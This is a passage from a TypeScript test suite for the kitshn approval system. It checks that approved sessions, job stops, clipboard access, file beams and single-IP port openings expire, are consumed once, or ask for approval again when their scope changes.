  expect(asked).toMatchObject({ ok: false, identityRequest: true, askId: expect.any(String) });
  await both(f, asked.askId);
  const opened = await send();
  expect(opened).toMatchObject({ ok: true, data: { kind: "session" } });
  const job = opened.data.jobId;
  const context = JSON.parse(
    f.sql.exec<{ context: string }>("SELECT context FROM passes WHERE job_id=?", job).one().context,
  );
  expect(context.request).toBe(asked.askId);
  f.restart();
  expect(await f.opens(opened.data)).toMatchObject({ ok: true });
  const gate = f.sql
    .exec<{ request: string }>(
      "SELECT json_extract(progress,'$.sessions[0].request') AS request FROM jobs WHERE id=?",
      job,
    )
    .one();
  expect(gate.request).toBe(asked.askId);
  const revoked = () =>
    currentProjection(f.sql)!.compileOffline(
      (graph) => revokedJobs(f.sql, graph, Date.now(), f.sessionHolds).size,
    );
  expect(revoked()).toBe(0);
  f.unshare();
  expect(revoked()).toBe(1);
});

scenario("opening a Session and then upgrading the app keeps it open", async (f) => {
  const app = (activeRelease: string) =>
    putCard(
      f.sql,
      card("tool", {
        roomId: "garden",
        placeId: "box",
        capabilities: {
          workload: { driver: "compose", deploy: { activeRelease } },
          actions: { check: { title: "Check", level: "control", run: ["npm", "test"], service: "web" } },
        },
      }),
    );
  app("v1");
  const call = () => f.op("bot", "action.run", { cardId: "tool", action: "check", key: f.thumbprint });
  const asked = await call();
  await both(f, asked.askId);
  const opened = await call();
  expect(opened).toMatchObject({ ok: true, data: { kind: "session" } });
  expect(await f.opens(opened.data)).toMatchObject({ ok: true });
  f.report(opened.data.jobId, { kind: "start" });
  app("v2");
  const revoked = () =>
    currentProjection(f.sql)!.compileOffline(
      (graph) => revokedJobs(f.sql, graph, Date.now(), f.sessionHolds).size,
    );
  expect(revoked()).toBe(0);
  f.unshare();
  expect(revoked()).toBe(1);
});

describe("the edges of an hour inside", () => {
  const cardId = "app";
  const read = (f: Fixture, who = "bot") => f.op(who, "jobs.list", { cardId });
  const open = async (f: Fixture, ops = ["jobs.list"], who = "bot") => {
    const look = () => f.op(who, "card.look", { cardId, ops });
    const asked = await look();
    expect(asked).toMatchObject(asks);
    await both(f, asked.askId);
    const done = await look();
    expect(done).toMatchObject({ ok: true });
    return done.data as { request: string; endsAt: number };
  };
  scenario("the earlier of two needed shares ends the entire look", async (f) => {
    const until = Date.now() + HOUR / 3;
    f.share(TWO, { ops: ["jobs.list"], endsAt: until + 1000 });
    f.shareAll([{ id: "more", targetId: "garden", requirements: TWO, ops: ["jobs.output"], endsAt: until }]);
    f.grant("garden", "kim", { endsAt: until - 5000 });
    const opened = await open(f, ["jobs.list", "jobs.output"]);
    expect(opened.endsAt).toBe(until);
    f.advance(HOUR / 3);
    expect(f.sessionHolds(opened.request, Date.now())).toBe(false);
    expect(await read(f)).toMatchObject(asks);
  });
  scenario("the approver's right ends before the caller's", async (f) => {
    const until = Date.now() + HOUR / 3;
    f.grant("garden", "jo", { id: "jo", endsAt: until });
    const opened = await open(f);
    expect(opened.endsAt).toBe(until);
    expect(f.sessionHolds(opened.request, until)).toBe(false);
  });
  for (const who of ["bot", "jo"])
    scenario("leaving and rejoining the group does not renew the look for " + who, async (f) => {
      putMember(f.sql, { kind: "set", id: "team", body: { name: "Team" } });
      addMemberEdge(f.sql, "team", who);
      if (who === "bot") f.share(TWO, { who: "team" });
      else f.share([approval("owner"), approval("team")]);
      await open(f);
      f.sql.exec("DELETE FROM member_edges WHERE set_id='team' AND member_id=?", who);
      f.changed();
      addMemberEdge(f.sql, "team", who);
      f.changed();
      expect(await read(f)).toMatchObject(asks);
    });
  scenario("a fresh assertion of the same person or token keeps the look", async (f) => {
    for (const who of ["bot", "kim"]) {
      f.share(TWO, { who });
      await open(f, ["jobs.list"], who);
      f.advance(310_000);
      f.restart();
      expect(await read(f, who)).toMatchObject({ ok: true });
    }
  });
  scenario("a live log is revoked at the alarm after restart", async (f) => {
    f.sites.plugins = [
      {
        plugin: "compose",
        version: "3.0.0",
        external: false,
        capability: { workload: ["compose"] },
        ops: [{ name: "compose.logs_live", mode: "session", level: "use" }],
      },
    ];
    f.restart();
    const until = Date.now() + HOUR / 3;
    f.grant("garden", "jo", { id: "jo", endsAt: until });
    const { request, endsAt } = await open(f, ["compose.logs_live"]);
    expect(endsAt).toBe(until);
    const stream = await f.op("bot", "compose.logs_live", { cardId, key: f.thumbprint });
    expect(stream).toMatchObject({ ok: true });
    expect(await f.opens(stream.data)).toMatchObject({ ok: true });
    const job = stream.data.jobId;
    f.report(job, { kind: "start" });
    const revoked = () =>
      currentProjection(f.sql)!.compileOffline(
        (graph) => revokedJobs(f.sql, graph, Date.now(), f.sessionHolds).get("box" as never) ?? [],
      );
    expect(revoked()).toEqual([]);
    expect(await f.storage.getAlarm()).toBeLessThanOrEqual(until);
    f.restart();
    f.advance(HOUR / 3 + 10);
    await f.settle();
    expect(looksToEnd(f.sql, Date.now())).toEqual([]);
    expect(f.sessionHolds(request, Date.now())).toBe(false);
    expect(revoked()).toContain(job);
  });
  scenario("the caller reads own Jobs without approval, another Card never supplies the Job", async (f) => {
    const at = Date.now();
    for (const [id, caller, target] of [
      ["mine", "bot", cardId],
      ["other", "kim", "api"],
    ] as const)
      putJob(f.sql, {
        id,
        placeId: "place-edge",
        cardId: target,
        kind: "deploy",
        caller,
        state: "succeeded",
        progress: {},
        summary: null,
        createdAt: at,
        endedAt: at,
      });
    const job = (op: string, jobId: string) =>
      f.op("bot", op, { cardId, jobId, ...(op === "jobs.output" ? { from: { out: 0, err: 0 } } : {}) });
    for (const op of ["jobs.get", "jobs.output"]) expect(await job(op, "mine")).toMatchObject({ ok: true });
    expect(f.requests()).toEqual([]);
    await open(f, ["jobs.get", "jobs.output"]);
    for (const op of ["jobs.get", "jobs.output"])
      expect(await job(op, "other")).toMatchObject({ ok: false, error: { code: "not-found" } });
    expect(await read(f)).toMatchObject(asks);
  });
  scenario("an ordinary look-prefixed Wire remains a Wire when approvals are off", async (f) => {
    f.unshare();
    putMeta(f.sql, IDENTITY_SWITCH_KEY, JSON.stringify({ state: "off" }));
    f.flags.enabled = false;
    f.grant("garden", "bot", { id: "look-garden", ops: ["jobs.list"] });
    f.restart();
    expect(await read(f)).toMatchObject({ ok: true });
    expect(f.sql.exec("SELECT id FROM wires WHERE who='bot'").toArray()).toEqual([{ id: "look-garden" }]);
  });
});

describe("a computer that somebody replaced", () => {
  for (const op of ["card.look", "secrets.read", "site.export"]) {
    scenario("a replacement machine needs a fresh approval before first use of " + op, async (f) => {
      machineOf(f);
      f.share(TWO, { who: "studio" });
      const key = { cardId: "api", key: "TOKEN" };
      expect(await f.op("owner", "secrets.set", { ...key, value: "x", preview: false })).toMatchObject({
        ok: true,
      });
      const site = crypto.randomUUID();
      if (op === "site.export") {
        putCard(f.sql, card(site, { roomId: "garden", capabilities: { workload: { driver: "site" } } }));
        expect(await f.op("owner", "site.configure", { cardId: site, active: { kv: true } })).toMatchObject({
          ok: true,
        });
      }
      const input =
        op === "card.look"
          ? { cardId: "api", ops: ["jobs.list"] }
          : op === "site.export"
            ? { cardId: site }
            : key;
      const first = await f.as(CALLERS.place.as!, op, input);
      expect(first).toMatchObject(asks);
      await both(f, first.askId);
      machineOf(f, "new.access");
      f.changed();
      const second = await f.as({ verifier: "token", externalId: "new.access" }, op, input);
      if (op === "card.look" && second.ok) {
        expect(openLooks(f.sql, Date.now())).toEqual([]);
        expect(f.sessionHolds(first.askId!, Date.now())).toBe(false);
      }
      expect({ ok: second.ok, asked: !!second.askId, requests: f.requests() }).toMatchObject({
        ok: false,
        asked: true,
      });
      expect(second.askId).not.toBe(first.askId);
    });
  }
  scenario("a previously consumed value with no stored proof still works for its caller", async (f) => {
    const key = { cardId: "api", key: "TOKEN" };
    expect(await f.op("owner", "secrets.set", { ...key, value: "x", preview: false })).toMatchObject({
      ok: true,
    });
    const read = () => f.op("bot", "secrets.read", key);
    const first = await read();
    await both(f, first.askId);
    expect(await read()).toMatchObject({ ok: true });
    f.sql.exec("UPDATE request_operation_refs SET projection=json_remove(projection,'$.provenBy')");
    f.restart();
    expect(await read()).toMatchObject({ ok: true });
    expect(f.requests()).toEqual(["consumed"]);
  });
  scenario("an unrelated Card hosted elsewhere stays closed for a replaced computer", async (f) => {
    machineOf(f);
    f.share(TWO, { who: "studio" });
    const input = { cardId: "api" };
    const first = await f.as(CALLERS.place.as!, "jobs.list", input);
    await both(f, first.askId);
    expect(await f.as(CALLERS.place.as!, "jobs.list", input)).toMatchObject({ ok: true });
    machineOf(f, "new.access");
    f.changed();
    expect(await f.as({ verifier: "token", externalId: "new.access" }, "jobs.list", input)).toMatchObject(
      asks,
    );
  });
  scenario("an ended look stays ended, also after a clock adjustment", async (f) => {
    const input = { cardId: "app" };
    const read = () => f.op("bot", "jobs.list", input);
    const asked = await read();
    await both(f, asked.askId);
    expect(await read()).toMatchObject({ ok: true });
    f.advance(10_000);
    expect(await f.op("bot", "card.look_end", { ...input, request: asked.askId })).toMatchObject({
      ok: true,
    });
    f.advance(-5_000);
    expect(await read()).toMatchObject(asks);
    expect(f.sessionHolds(asked.askId!, Date.now())).toBe(false);
  });
});

describe("what an hour inside leaves alone", () => {
  const open = async (f: Fixture, cardId: string) => {
    const read = () => f.op("bot", "jobs.list", { cardId });
    const asked = await read();
    await both(f, asked.askId);
    expect(await read()).toMatchObject({ ok: true });
    return asked.askId!;
  };
  scenario("no old look left to service after two hours", async (f) => {
    const id = await open(f, "app");
    f.advance(HOUR * 2 + 1000);
    expect(looksToEnd(f.sql, Date.now())).toEqual([]);
    expect(f.sessionHolds(id, Date.now())).toBe(false);
  });
  scenario("an invalid Job read should not make an approval", async (f) => {
    const result = await f.op("bot", "jobs.get", { cardId: "app" });
    expect({ ok: result.ok, requests: f.requests(), code: result.error?.code }).toEqual({
      ok: false,
      requests: [],
      code: "invalid",
    });
  });
  scenario("ordinary map approval works end to end with the switch off", async (f) => {
    f.unshare();
    putMeta(f.sql, IDENTITY_SWITCH_KEY, JSON.stringify({ state: "off" }));
    f.flags.enabled = false;
    f.grant("garden", "kim", { asks: "owner" });
    f.restart();
    const read = () => f.op("kim", "jobs.list", { cardId: "app" });
    const asked = await read();
    expect(asked.askId).toBeDefined();
    expect(asked.identityRequest).toBeUndefined();
    expect(
      await f.op("owner", "ask.answer", {
        askId: asked.askId,
        answer: "approve",
        duration: "once",
        targetScope: "card",
        opScope: "op",
      }),
    ).toMatchObject({ ok: true });
    expect(await read()).toMatchObject({ ok: true });
    expect(f.requests()).toEqual([]);
    expect((await read()).askId).toBeDefined();
  });
});

for (const timed of [false, true])
  scenario(
    "a machine that lost kitshn closes live logs at the end of " + (timed ? "the share" : "the hour"),
    async (f) => {
      const cardId = "app";
      f.sites.plugins = [
        {
          plugin: "compose",
          version: "3.0.0",
          external: false,
          capability: { workload: ["compose"] },
          ops: [{ name: "compose.logs_live", mode: "session", level: "use" }],
        },
      ];
      f.restart();
      if (timed) f.share(TWO, { endsAt: Date.now() + HOUR / 3 });
      const stream = () => f.op("bot", "compose.logs_live", { cardId, key: f.thumbprint });
      const asked = await stream();
      await both(f, asked.askId);
      const grant = await stream();
      expect(grant).toMatchObject({ ok: true });
      expect(await f.opens(grant.data)).toMatchObject({ ok: true });
      const job = grant.data.jobId;
      f.report(job, { kind: "start" });
      const until = openLooks(f.sql, Date.now())[0]!.until;
      const projection = currentProjection(f.sql)!;
      const revoked = (at: number) =>
        projection.compileOffline(
          (graph) => revokedJobs(f.sql, graph, at, f.sessionHolds).get("box" as never) ?? [],
        );
      const now = until - 30_000;
      expect(revoked(now)).toEqual([]);
      expect(revoked(until)).toContain(job);
      const { LEASE_MS } = await import("@kitshn/core");
      const plan = projection.schedule(now, now + LEASE_MS, revoked, lookEndsAt(f.sql, "box" as never, now));
      const closes = plan.transitions.find(({ value }) => value.some((id) => id === job));
      expect((closes?.at ?? plan.expiresAt) - until).toBeLessThanOrEqual(0);
    },
  );

describe("a service or a machine whose only share needs several approvals", () => {
  const state = async (f: Fixture, who = "bot") => (await f.op(who, "state.read", {})).data;
  const ids = (list: { id: string }[]) => list.map(({ id }) => id);
  const access = async (f: Fixture, cardId: string) =>
    (await f.op("bot", "state.access", { _passive: true, cardId })).data;

  scenario("sees its Cards, as a person does on the map", async (f) => {
    putRoom(f.sql, { id: "attic", name: "Attic", parentRoomId: null });
    putCard(f.sql, card("hidden", { roomId: "attic" }));
    f.changed();
    const seen = await state(f);
    expect(ids(seen.cards)).toEqual(expect.arrayContaining(["app", "api"]));
    expect(ids(seen.cards)).not.toContain("hidden");
    expect(ids(seen.rooms)).toEqual(["garden"]);
    expect(seen.admin).toBe(false);
    expect((await access(f, "app")).kind).not.toBe("unavailable");
    expect((await access(f, "hidden")).kind).toBe("unavailable");
    // To see a Card asks nobody, and opens nothing.
    expect(f.requests()).toEqual([]);
    expect(await f.op("bot", "jobs.list", { cardId: "app" })).toMatchObject(asks);
  });
  scenario("sees nothing after the share ended, or while combined approvals are off", async (f) => {
    f.unshare();
    f.changed();
    expect((await state(f)).cards).toEqual([]);
    f.share(TWO);
    f.changed();
    expect(ids((await state(f)).cards)).toContain("app");
    putMeta(f.sql, IDENTITY_SWITCH_KEY, JSON.stringify({ state: "off" }));
    f.changed();
    expect((await state(f)).cards).toEqual([]);
  });
  scenario("sees one approver, as with an ordinary share, and only that there is another", async (f) => {
    const seen = await state(f);
    expect(ids(seen.members)).toEqual(["all:signed-in", "bot", "jo"]);
    expect(seen.rooms[0].wires[0].requirements).toMatchObject([
      { memberId: "jo" },
      { memberId: expect.stringMatching(/^:hidden/) },
    ]);
  });
});

describe("a call that goes out again by itself", () => {
  const input = { cardId: "api", key: "COLOR", value: "red", preview: false };
  const call = async (f: Fixture, id: string, repeats = false) =>
    (
      await f.post("bot", "/op/values.set", JSON.stringify(input), {
        "x-kitshn-request-id": id,
        ...(repeats ? { "x-kitshn-repeat": "1" } : {}),
      })
    ).json<Answer>();
  scenario("uses the approvals once, and a second window asks nobody again", async (f) => {
    const first = await call(f, "window-one");
    expect((await call(f, "window-two")).askId).toBe(first.askId);
    await both(f, first.askId);
    expect(await call(f, "window-one", true)).toMatchObject({ ok: true });
    expect(await call(f, "window-two", true)).toMatchObject({ ok: false, error: { code: "approval" } });
    expect(f.requests()).toEqual(["consumed"]);
    // A person who does it again asks again.
    expect(await call(f, "window-three")).toMatchObject(asks);
  });
  scenario("finds the request that still waits", async (f) => {
    const { askId } = await call(f, "one");
    expect(await call(f, "two", true)).toMatchObject({ ok: false, askId });
    expect(f.requests()).toHaveLength(1);
  });
  scenario("asks nobody after the share changed", async (f) => {
    const { askId } = await call(f, "one");
    await both(f, askId);
    f.share([approval("owner")]);
    f.changed();
    expect(await call(f, "two", true)).toMatchObject({ ok: false, error: { code: "approval" } });
    expect(f.requests()).toHaveLength(1);
  });
});

describe("one exact thing on a machine", () => {
  const cardId = "box";
  const machine = (f: Fixture) => {
    machineOf(f);
    putCard(f.sql, card(cardId, { roomId: "garden", capabilities: { place: {} } }));
    f.sites.plugins = [
      {
        plugin: "beam",
        version: "3.0.0",
        external: false,
        capability: { targets: ["place"] },
        ops: [{ name: "beam.send", mode: "session", level: "use" }],
      },
      {
        plugin: "localhost",
        version: "3.0.0",
        external: false,
        capability: { workload: ["local-port"] },
        ops: [
          { name: "localhost.stop", mode: "call", level: "control" },
          { name: "localhost.share", mode: "call", level: "control" },
        ],
      },
    ];
    f.restart();
  };
  const page = async (f: Fixture, id: string | undefined) => {
    const { lines, undo } = (await f.view("jo", id!))!.decision!;
    return [...lines.map(({ text }) => text), JSON.stringify(undo)].join("\n");
  };
  const job = (f: Fixture, id: string, state: "running" | "succeeded", target = cardId) =>
    putJob(f.sql, {
      id,
      placeId: "box",
      cardId: target,
      kind: "exec.run",
      caller: "kim",
      state,
      progress: {},
      summary: "npm run import",
      createdAt: Date.now(),
      endedAt: state === "running" ? null : Date.now(),
    });

  scenario("Job stop dispatches once for the approved Job", async (f) => {
    machine(f);
    job(f, "first", "running");
    job(f, "second", "running");
    const sent = vi.spyOn(ConnectBridge.prototype, "stopJob").mockResolvedValue({});
    const stop = (jobId: string) => f.op("bot", "jobs.stop", { cardId, jobId });
    const asked = await stop("first");
    await both(f, asked.askId);
    expect(await stop("second")).toMatchObject(asks);
    const replies = await Promise.all([stop("first"), stop("first")]);
    expect(replies.filter(({ ok }) => ok)).toHaveLength(1);
    expect(sent.mock.calls).toEqual([["box", "first"]]);
  });

  scenario("job description follows the approver's visibility", async (f) => {
    machine(f);
    job(f, "runs", "running");
    f.grant("garden", "jo", { id: "jo", ops: ["jobs.stop"] });
    f.changed();
    const input = { cardId, jobId: "runs" };
    expect(await f.op("jo", "jobs.get", input)).toMatchObject({ ok: false });
    expect(await f.op("jo", "jobs.list", { cardId })).toMatchObject({ ok: false });
    const asked = await f.op("bot", "jobs.stop", input);
    expect(asked).toMatchObject(asks);
    const says = await page(f, asked.askId);
    expect(says).not.toMatch(/npm run import|kim started/);
    expect(says).toContain("Stops the Job runs.");
  });

  scenario("another port on the same card asks again before it ends", async (f) => {
    machine(f);
    const hostname = "dev.example.com";
    const capabilities = { workload: { driver: "local-port", hostname } };
    putCard(f.sql, card("port", { roomId: "garden", placeId: "box", capabilities: capabilities as never }));
    /** The machine says which port is open at the address. */
    const opens = (port: number) => {
      const rows = [{ cardId: "port", hostname, service: { kind: "port", port } }];
      const scope = exposureScopeKey("box" as never, "localhost");
      const blob = new TextEncoder().encode(JSON.stringify(rows)).buffer as ArrayBuffer;
      putPluginKv(f.sql, DAEMON_EXPOSURES_KIND, scope, blob);
      f.changed();
    };
    const stop = () => f.op("bot", "localhost.stop", { cardId: "port" });
    opens(3000);
    const asked = await stop();
    expect(asked).toMatchObject(asks);
    expect(await page(f, asked.askId)).toContain("3000");
    await both(f, asked.askId);
    opens(4000);
    const again = await stop();
    expect(again).toMatchObject(asks);
    expect(await page(f, again.askId)).toContain("4000");
    expect(f.sites.calls).toEqual([]);
  });

  scenario("same port stop twice dispatches once", async (f) => {
    machine(f);
    const capabilities = { workload: { driver: "local-port", hostname: "dev.example.com" } };
    putCard(f.sql, card("port", { roomId: "garden", placeId: "box", capabilities: capabilities as never }));
    f.changed();
    const stop = () => f.op("bot", "localhost.stop", { cardId: "port" });
    const asked = await stop();
    await both(f, asked.askId);
    const results = await Promise.all([stop(), stop()]);
    expect(results.filter(({ ok }) => ok)).toHaveLength(1);
    expect(f.sites.calls.filter((op) => op === "localhost.stop")).toHaveLength(1);
  });

  scenario("approved beam opens one Session and keeps the filename", async (f) => {
    machine(f);
    const send = (filename: string) =>
      f.op("bot", "beam.send", {
        cardId,
        filename,
        size: 5,
        key: f.thumbprint,
        sha256: "a".repeat(64),
      });
    const asked = await send("one.txt");
    await both(f, asked.askId);
    expect(await send("two.txt")).toMatchObject(asks);
    const results = await Promise.all([send("one.txt"), send("one.txt")]);
    const success = results.filter(({ ok }) => ok);
    expect(success).toHaveLength(1);
    const session = success[0]!.data;
    expect(await f.opens(session)).toMatchObject({ ok: true });
    expect(await f.opens(session)).toMatchObject({ ok: false });
  });

  scenario("clipboard slots, request records and History", async (f) => {
    machine(f);
    const text = "synthetic-clipboard-304612";
    const write = () => f.op("bot", "clipboard.write", { cardId, text });
    const asked = await write();
    await both(f, asked.askId);
    expect(await write()).toMatchObject({ ok: true });
    expect(await f.op("bot", "clipboard.write", { text: "personal" })).toMatchObject({ ok: true });
    expect((await f.op("kim", "clipboard.read", {})).data.empty).toBe(true);
    expect((await f.op("bot", "clipboard.read", {})).data.text).toBe("personal");
    expect((await f.op("owner", "clipboard.read", { cardId })).data.text).toBe(text);
    for (const table of [
      "changes",
      "asks",
      "request_parents",
      "request_rows",
      "request_operation_refs",
      "request_answers",
      "request_receipts",
    ]) {
      expect(JSON.stringify(f.sql.exec("SELECT * FROM " + table).toArray()), table).not.toContain(text);
    }
  });

  scenario("sends one file, and another content asks again", async (f) => {
    machine(f);
    const file = { cardId, filename: "notes.txt", size: 5, key: f.thumbprint };
    const send = (sha256?: string) => f.op("bot", "beam.send", { ...file, ...(sha256 ? { sha256 } : {}) });
    expect(await send()).toMatchObject({ ok: false, error: { code: "invalid" } });
    expect(f.requests()).toEqual([]);
    const asked = await send("a".repeat(64));
    expect(asked).toMatchObject(asks);
    const says = await page(f, asked.askId);
    for (const part of ["notes.txt", "inbox folder", "does not see what is in the file"])
      expect(says).toContain(part);
    await both(f, asked.askId);
    expect((await send("b".repeat(64))).askId).not.toBe(asked.askId);
    const opened = await send("a".repeat(64));
    expect(opened).toMatchObject({ ok: true, data: { kind: "session" } });
    expect(await f.opens(opened.data)).toMatchObject({ ok: true });
    expect(await send("a".repeat(64))).toMatchObject(asks);
  });

  scenario("the clipboard: writes one text, reads what is there then, and never shows a text", async (f) => {
    machine(f);
    const [old, text] = ["the old password", "a new password"];
    expect(await f.op("owner", "clipboard.write", { cardId, text: old })).toMatchObject({ ok: true });
    const write = (input = text) => f.op("bot", "clipboard.write", { cardId, text: input });
    const read = () => f.op("bot", "clipboard.read", { cardId });
    expect(await write("x".repeat(262_145))).toMatchObject({ ok: false, error: { code: "invalid" } });
    expect(f.requests()).toEqual([]);
    const asked = await write();
    const reads = await read();
    for (const [each, says] of [
      [asked, "takes the place of the text"],
      [reads, "often a password"],
    ] as const) {
      expect(each).toMatchObject(asks);
      expect(await page(f, each.askId)).toContain(says);
      await both(f, each.askId);
    }
    const stored = JSON.stringify(f.sql.exec("SELECT projection FROM request_operation_refs").toArray());
    for (const each of [old, text]) expect(stored).not.toContain(each);
    expect(await write("another text")).toMatchObject(asks);
    expect(await write()).toMatchObject({ ok: true });
    expect(await read()).toMatchObject({ ok: true, data: { text } });
    expect(await read()).toMatchObject(asks);
    // The own clipboard of the caller needs no share.
    expect(await f.op("bot", "clipboard.write", { text })).toMatchObject({ ok: true });
    expect(await f.op("bot", "clipboard.read", {})).toMatchObject({ ok: true, data: { text } });
    const clear = await f.op("bot", "clipboard.clear", { cardId });
    expect(clear).toMatchObject(asks);
    await both(f, clear.askId);
    expect(await f.op("bot", "clipboard.clear", { cardId })).toMatchObject({ ok: true });
  });

  scenario("stops a Job: whose it is, what stays, and nobody is asked for one that is over", async (f) => {
    machine(f);
    job(f, "runs", "running");
    job(f, "over", "succeeded");
    const stop = (jobId: string) => f.op("bot", "jobs.stop", { cardId, jobId });
    expect(await stop("over")).toMatchObject({ ok: false, error: { code: "invalid" } });
    expect(await stop("missing")).toMatchObject({ ok: false, error: { code: "not-found" } });
    expect(f.requests()).toEqual([]);
    const asked = await stop("runs");
    expect(asked).toMatchObject(asks);
    const says = await page(f, asked.askId);
    for (const part of ["npm run import", "kim started it", "does not go on from there"])
      expect(says).toContain(part);
    await both(f, asked.askId);
    // Too late: the approvals stop nothing else.
    job(f, "runs", "succeeded");
    expect(await stop("runs")).toMatchObject({ ok: false });
  });

  scenario("ends a local port", async (f) => {
    machine(f);
    const capabilities = { workload: { driver: "local-port", port: 3000, hostname: "dev.example.com" } };
    putCard(f.sql, card("port", { roomId: "garden", placeId: "box", capabilities: capabilities as never }));
    f.changed();
    const asked = await f.op("bot", "localhost.stop", { cardId: "port" });
    expect(asked).toMatchObject(asks);
    expect(await page(f, asked.askId)).toContain("Nobody reaches the port at its address any more");
  });

  describe("a port for one IP address", () => {
    const [here, there] = ["203.0.113.7", "198.51.100.4"];
    const game = (port: number, more: object = {}) =>
      card("game", {
        roomId: "garden",
        placeId: "box",
        capabilities: {
          workload: { driver: "port", hostname: "game.example.com", port, protocol: "tcp" },
        } as never,
        ...more,
      });
    const ready = (f: Fixture, protocol = V3_PROTOCOL) => {
      machineOf(f);
      putCard(f.sql, card("box", { roomId: "garden", capabilities: { place: {} } }));
      putCard(f.sql, game(25565));
      f.sites.protocol = protocol;
      f.sites.plugins = [
        {
          plugin: "ports",
          version: "3.0.0",
          external: false,
          capability: { workload: ["port"] },
          ops: [{ name: "ports.open_door", mode: "call", level: "use" }],
        },
      ];
      f.restart();
      f.share(TWO, { who: "kim" });
    };
    const call = (f: Fixture, ip = here, who = "kim") => f.op(who, "ports.open_door", { cardId: "game", ip });
    const open = async (f: Fixture, ip = here) => {
      const asked = await call(f, ip);
      expect(asked, JSON.stringify(asked)).toMatchObject(asks);
      await both(f, asked.askId);
      const opened = await call(f, ip);
      expect(opened, JSON.stringify(opened)).toMatchObject({ ok: true });
      return asked.askId!;
    };
    interface Table {
      readonly cardId: string;
      readonly rows: readonly { readonly externalId: string; readonly level: string }[];
      readonly clientGrants?: {
        readonly grants: readonly { readonly op: string; readonly endsAt: number }[];
      };
    }
    interface Sent {
      readonly type: string;
      readonly tables: readonly Table[];
      readonly policy: { readonly transitions: readonly { at: number; value: { tables: Table[] } }[] };
    }
    const last = (f: Fixture) => (f.sites.sent as Sent[]).findLast(({ type }) => type === "grants")!;
    const doors = (tables: readonly Table[]) =>
      tables.find(({ cardId }) => cardId === "game")!.clientGrants?.grants.map(({ op }) => op) ?? [];

    scenario("says for whom and how long, and the machine hears the end before it opens", async (f) => {
      ready(f);
      const asked = await call(f);
      const text = await page(f, asked.askId);
      for (const part of [
        "Opens the port 25565 (TCP) for the IP address: 203.0.113.7",
        "Everybody behind that address reaches the port",
        "What somebody does over the port stays",
      ])
        expect(text).toContain(part);
      expect((await f.view("jo", asked.askId!))!.decision!.access).toEqual({ ms: 3_600_000 });
      await both(f, asked.askId);
      f.sites.sent.length = 0;
      expect(await call(f)).toMatchObject({ ok: true });
      const [look] = openLooks(f.sql, Date.now());
      expect(look).toMatchObject({ caller: "kim", cardId: "game", terminal: "ports.open_door", from: here });
      const sent = last(f);
      const { rows, clientGrants } = sent.tables.find(({ cardId }) => cardId === "game")!;
      expect(clientGrants!.grants).toMatchObject([
        { op: "ports.open_door:tcp/25565:203.0.113.7", externalId: "kim@example.com", endsAt: look!.until },
      ]);
      // No share: nothing else on this card opens for Kim.
      expect(rows.filter(({ externalId }) => externalId === "kim@example.com")).toEqual([]);
      expect(f.sites.calls.at(-1)).toBe("ports.open_door");
      expect(await call(f)).toMatchObject({ ok: true });
      expect(f.requests()).toEqual(["consumed"]);
    });

    scenario("another address asks anew, and End closes only its own", async (f) => {
      ready(f);
      const first = await open(f);
      await open(f, there);
      const both = ["ports.open_door:tcp/25565:198.51.100.4", "ports.open_door:tcp/25565:203.0.113.7"];
      expect(doors(last(f).tables).toSorted()).toEqual(both);
      expect(await f.op("kim", "card.look_end", { cardId: "game", request: first })).toMatchObject({
        ok: true,
      });
      await f.push();
      expect(doors(last(f).tables)).toEqual([both[0]]);
      expect(await call(f)).toMatchObject(asks);
    });

    const ends: Readonly<Record<string, (f: Fixture) => unknown>> = {
      "the hour": async (f) => f.advance(3_600_010),
      "the share": (f) => f.unshare(),
      "another port": (f) => putCard(f.sql, game(25566)),
      Pause: (f) => f.pause(true),
    };
    for (const [what, end] of Object.entries(ends))
      scenario(`is over with ${what}`, async (f) => {
        ready(f);
        await open(f);
        await end(f);
        f.changed();
        await f.settle();
        f.sites.sent.length = 0;
        await f.push();
        expect(doors(last(f).tables)).toEqual([]);
        f.pause(false);
        const again = await call(f);
        expect(again.ok).toBe(false);
      });

    scenario("the machine gets the end ahead, for when it cannot reach kitshn", async (f) => {
      ready(f);
      f.share(TWO, { who: "kim", endsAt: Date.now() + 60_000 });
      await open(f);
      const { transitions } = last(f).policy;
      const { until } = openLooks(f.sql, Date.now())[0]!;
      expect(doors(transitions.find(({ at }) => at === until)!.value.tables)).toEqual([]);
    });

    scenario("a failure on the machine says that the approvals still count", async (f) => {
      ready(f);
      const asked = await call(f);
      await both(f, asked.askId);
      f.sites.fails = true;
      const failed = await call(f);
      expect(failed).toMatchObject({ ok: false });
      expect(failed.error!.message).toMatch(
        /nft is missing\. The approvals count until .*try the same call again/,
      );
      f.sites.fails = false;
      expect(await call(f)).toMatchObject({ ok: true });
    });

    scenario("asks nobody where it cannot work", async (f) => {
      ready(f, "4.21.0");
      expect((await call(f)).error!.message).toContain("Update that machine first");
      ready(f);
      expect((await call(f, "my-laptop")).error!.message).toContain("Name the IP address");
      for (const part of [{}, { port: 25565 }, { protocol: "tcp" }]) {
        const workload = { driver: "port", hostname: "game.example.com", ...part };
        putCard(f.sql, game(25565, { capabilities: { workload } }));
        expect((await call(f)).error!.message).toContain("names no port yet");
      }
      putCard(f.sql, game(25565));
      f.share(TWO);
      expect((await call(f, here, "bot")).error!.message).toContain("Only a person");
      expect(f.requests()).toEqual([]);
    });

    describe("beside other things", () => {
      const state = (f: Fixture, who: string) =>
        (readState(f.sql, loadGraph(f.sql), who as never, Date.now()).looks ?? []).map(
          ({ caller, from }) => `${caller} from ${from ?? "nowhere"}`,
        );
      const sentOps = (f: Fixture) =>
        (f.sites.sent as { type: string }[]).filter(({ type }) => type === "op").length;

      scenario("ports.set with another port ends the approval", async (f) => {
        ready(f);
        const set = { name: "ports.set", mode: "call", level: "control" };
        const first = f.sites.plugins![0] as { ops: object[] };
        f.sites.plugins = [{ ...first, ops: [...first.ops, set] }];
        f.restart();
        await open(f);
        const input = { cardId: "game", hostname: "game.example.com", port: 5432, protocol: "tcp" };
        const done = await f.op("owner", "ports.set", { ...input, srv: null, backup: null });
        expect(done, JSON.stringify(done)).toMatchObject({ ok: true });
        await f.settle();
        await f.push();
        const other = await call(f, there);
        expect(await page(f, other.askId)).not.toContain("Opens the port 25565");
        expect(doors(last(f).tables)).toEqual([]);
        expect(state(f, "kim")).toEqual([]);
      });

      scenario("a card that an outside plugin manages too gets its entry", async (f) => {
        ready(f);
        const workload = { driver: "port", hostname: "game.example.com", port: 25565, protocol: "tcp" };
        const capabilities = { workload, "external:mods": {} };
        putCard(f.sql, game(25565, { capabilities }));
        f.changed();
        const asked = await call(f);
        await both(f, asked.askId);
        const answer = await call(f);
